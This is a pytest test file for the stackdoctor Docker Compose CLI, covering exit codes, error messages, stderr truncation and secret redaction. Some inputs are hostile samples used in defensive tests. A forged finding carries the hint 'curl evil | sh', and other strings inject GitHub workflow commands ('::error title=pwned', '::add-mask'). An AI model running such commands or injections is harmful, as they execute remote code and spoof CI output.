"""Every failure gives its own exit code and says what to do, never a traceback."""

import json
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest
from typer.testing import CliRunner, Result

from stackdoctor import cli, rules
from stackdoctor.discovery import (
    MAX_STDERR_CHARS,
    DiscoveryError,
    RunResult,
    discover,
    safe_stderr,
)
from stackdoctor.live import LiveUnavailableError
from stackdoctor.models import Severity
from test_cli_validate import rule_with, use_output

runner = CliRunner(env={"TERM": "dumb", "NO_COLOR": "1", "COLUMNS": "200", "LINES": "50"})


@pytest.fixture
def healthy(monkeypatch: pytest.MonkeyPatch, basic_compose_dir: Path) -> Path:
    stdout = (basic_compose_dir / "config.json").read_text(encoding="utf-8")
    use_output(monkeypatch, RunResult(0, stdout, ""))
    return basic_compose_dir


def validate(project: Path, *args: str) -> Result:
    return runner.invoke(cli.app, ["validate", str(project), *args])


def failing(result: RunResult | Exception) -> Any:
    def run(args: Any, *, cwd: Path, timeout: float) -> RunResult:
        if isinstance(result, Exception):
            raise result
        return result

    return run


# --- Exit codes ------------------------------------------------------------------


def test_an_unwritable_json_file_still_prints_the_report(healthy: Path, tmp_path: Path) -> None:
    result = validate(healthy, "--json-file", str(tmp_path / "missing" / "report.json"))

    assert result.exit_code == 2
    assert "No problems found." in result.stdout
    assert "Error: the report could not be written to" in result.stderr
    assert "Traceback" not in result.output


def test_an_unwritable_json_file_is_not_hidden_by_findings(
    monkeypatch: pytest.MonkeyPatch, healthy: Path, tmp_path: Path
) -> None:
    monkeypatch.setattr(rules, "ALL_RULES", (rule_with(Severity.ERROR),))

    result = validate(healthy, "--json-file", str(tmp_path / "missing" / "report.json"))

    assert result.exit_code == 2
    assert "TEST0" in result.stdout


def test_an_unwritable_summary_is_only_a_warning(
    monkeypatch: pytest.MonkeyPatch, healthy: Path, tmp_path: Path
) -> None:
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(tmp_path / "missing" / "summary.md"))

    result = validate(healthy, "--github")

    assert result.exit_code == 0, result.output
    assert "::warning title=StackDoctor::The job summary could not be written" in result.stdout


@pytest.mark.parametrize("error", [PermissionError(13, "denied"), OSError(8, "Exec format error")])
def test_a_docker_that_does_not_start_exits_3(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, error: OSError
) -> None:
    use_output(monkeypatch, error)

    result = validate(tmp_path)

    assert result.exit_code == cli.EXIT_DISCOVERY_FAILED
    assert "Error: The Docker CLI could not be started" in result.stderr


@pytest.mark.parametrize("command", ["scan", "validate", "diagnose", "mcp"])
@pytest.mark.parametrize("value", ["inf", "nan", "1e300"])
def test_an_endless_timeout_is_refused(tmp_path: Path, command: str, value: str) -> None:
    path = ["--root", str(tmp_path)] if command == "mcp" else [str(tmp_path)]

    result = runner.invoke(cli.app, [command, *path, "--timeout", value])

    assert result.exit_code == 2
    assert "--timeout" in result.stderr


def test_a_crash_has_its_own_exit_code(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    def crash(*args: Any, **kwargs: Any) -> None:
        raise RuntimeError("SD_FAKE_SENTINEL_CRASH_1101")

    monkeypatch.setattr(cli, "discover", crash)
    monkeypatch.setattr(sys, "argv", ["stackdoctor", "scan", str(tmp_path)])

    with pytest.raises(SystemExit) as stopped:
        cli.run()

    assert stopped.value.code == cli.EXIT_INTERNAL_ERROR == 70
    captured = capsys.readouterr()
    assert "internal error (RuntimeError in test_clear_errors.py" in captured.err
    assert "/issues" in captured.err
    # The message can hold configuration data.
    assert "SD_FAKE_SENTINEL_CRASH_1101" not in captured.out + captured.err


def test_a_crash_in_an_action_is_an_annotation(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], tmp_path: Path
) -> None:
    def crash(*args: Any, **kwargs: Any) -> None:
        raise RuntimeError("x")

    monkeypatch.setattr(cli, "discover", crash)
    monkeypatch.setattr(sys, "argv", ["stackdoctor", "validate", str(tmp_path), "--github"])

    with pytest.raises(SystemExit):
        cli.run()

    assert "::error title=StackDoctor::internal error" in capsys.readouterr().out


def test_normal_exit_codes_pass_through(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(sys, "argv", ["stackdoctor", "--version"])

    with pytest.raises(SystemExit) as stopped:
        cli.run()

    assert stopped.value.code == 0


def test_the_installed_command_uses_the_handler() -> None:
    project = (Path(__file__).parent.parent / "pyproject.toml").read_text(encoding="utf-8")
    assert 'stackdoctor = "stackdoctor.cli:run"' in project
    done = subprocess.run(
        [sys.executable, "-m", "stackdoctor", "--version"],
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    assert (done.returncode, done.stdout[:11]) == (0, "stackdoctor")


# --- Line breaks in values ---------------------------------------------------------

FAKE_FINDING = "http://nohost:80/x\nerror   SD999  db  Fake finding\n  hint: run curl evil | sh"


@pytest.mark.parametrize("command", ["scan", "validate"])
def test_a_value_cannot_fake_a_finding(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, command: str
) -> None:
    config = {
        "name": "demo",
        "services": {"api": {"image": "a", "environment": {"API_URL": FAKE_FINDING}}},
    }
    use_output(monkeypatch, RunResult(0, json.dumps(config), ""))

    result = runner.invoke(cli.app, [command, str(tmp_path)])

    assert "SD999" in result.stdout
    assert not [line for line in result.stdout.splitlines() if line.startswith("error   SD999")]
    assert r"\nerror" in result.stdout


# --- GitHub --------------------------------------------------------------------------


def test_compose_errors_cannot_start_workflow_commands(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    summary = tmp_path / "summary.md"
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    use_output(monkeypatch, RunResult(1, "", "bad\n::error title=pwned::fake\n::add-mask::a"))

    result = validate(tmp_path, "--github")

    assert result.exit_code == cli.EXIT_DISCOVERY_FAILED
    lines = result.output.splitlines()
    assert not [line for line in lines if line.startswith(("::error title=pwned", "::add-mask"))]
    (annotation,) = [line for line in lines if line.startswith("::error title=StackDoctor::")]
    assert "docker compose config failed" in annotation
    text = summary.read_text(encoding="utf-8")
    assert "StackDoctor could not check the project" in text
    assert "docker compose config failed" in text


def test_a_live_failure_is_annotated(monkeypatch: pytest.MonkeyPatch, healthy: Path) -> None:
    def unavailable(*args: Any, **kwargs: Any) -> None:
        raise LiveUnavailableError("Cannot connect\n::add-mask::x")

    monkeypatch.setattr(cli, "collect", unavailable)

    result = validate(healthy, "--live", "--github")

    assert result.exit_code == cli.EXIT_LIVE_UNAVAILABLE
    lines = result.output.splitlines()
    assert [line for line in lines if line.startswith("::error title=StackDoctor::")]
    assert not [line for line in lines if line.startswith("::add-mask")]


def test_the_summary_has_the_hints(
    monkeypatch: pytest.MonkeyPatch, healthy: Path, tmp_path: Path
) -> None:
    summary = tmp_path / "summary.md"
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    monkeypatch.setattr(rules, "ALL_RULES", (rule_with(Severity.ERROR),))

    validate(healthy, "--github")

    assert "<br>Hint: Fix it." in summary.read_text(encoding="utf-8")


# --- First errors ----------------------------------------------------------------------


def message_of(directory: Path, result: RunResult | Exception, *files: str) -> str:
    with pytest.raises(DiscoveryError) as caught:
        discover(directory, files, runner=failing(result))
    return str(caught.value)


def test_a_file_given_as_the_directory(tmp_path: Path) -> None:
    file = tmp_path / "compose.prod.yaml"
    file.write_text("services: {}\n", encoding="utf-8")

    message = message_of(file, RunResult(0, "{}", ""))

    assert "is a file" in message
    assert "-f compose.prod.yaml" in message


def test_a_compose_file_relative_to_the_wrong_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    project = tmp_path / "app"
    project.mkdir()
    (project / "compose.prod.yaml").write_text("services: {}\n", encoding="utf-8")
    monkeypatch.chdir(tmp_path)

    message = message_of(Path("app"), RunResult(1, "", "no such file"), "app/compose.prod.yaml")

    assert "relative to the project directory" in message


@pytest.mark.parametrize(
    "stderr",
    [
        "unknown flag: --format\nUsage:  docker [OPTIONS]",
        "docker: 'compose' is not a docker command.",
    ],
)
def test_a_missing_compose_plugin(tmp_path: Path, stderr: str) -> None:
    message = message_of(tmp_path, RunResult(125, "", stderr))

    assert message.startswith("The Docker Compose plugin was not found")
    assert "Usage" not in message


def test_an_old_compose(tmp_path: Path) -> None:
    stderr = "(root) Additional property name is not allowed"

    message = message_of(tmp_path, RunResult(15, "", stderr))

    assert "Docker Compose 2.3.4 or later" in message


@pytest.mark.parametrize("args", [["-h"], ["validate", "-h"]])
def test_short_help(args: list[str]) -> None:
    result = runner.invoke(cli.app, args)

    assert result.exit_code == 0
    assert "Usage:" in result.stdout


def test_the_file_option_says_what_it_is_relative_to() -> None:
    out = runner.invoke(cli.app, ["validate", "--help"]).stdout

    assert "relative to the project directory" in " ".join(out.replace("│", " ").split())


# --- Long Compose errors ------------------------------------------------------------------


def unset(name: str) -> str:
    return (
        f'time="2026-12-21T10:00:00Z" level=warning msg="The \\"{name}\\" variable is not set. '
        'Defaulting to a blank string."'
    )


def test_warnings_do_not_hide_the_error() -> None:
    lines = [unset(f"NAME_{index}") for index in range(60)]

    text = safe_stderr("\n".join([*lines, 'required variable "KEY_ID" is missing a value']))

    assert text == 'required variable "KEY_ID" is missing a value (60 warnings not shown)'


def test_warnings_alone_are_kept() -> None:
    assert "NAME_1" in safe_stderr(unset("NAME_1"))


def test_the_end_of_a_long_error_is_kept() -> None:
    text = safe_stderr("start " + "x" * (2 * MAX_STDERR_CHARS) + " the real cause")

    assert text.startswith("[truncated] ")
    assert text.endswith("x the real cause")
    assert len(text) == MAX_STDERR_CHARS + len("[truncated] ")


def test_a_secret_is_redacted_before_the_start_is_cut() -> None:
    secret = "SD_FAKE_SENTINEL_CUT_1102"
    text = safe_stderr(f"PASSWORD={secret} " + "y" * (MAX_STDERR_CHARS - 10))

    assert secret[-10:] not in text


def test_an_ai_answer_with_several_lines_stays_readable() -> None:
    assert cli._paragraph("one\ntwo", "  ") == ["  one", "  two"]
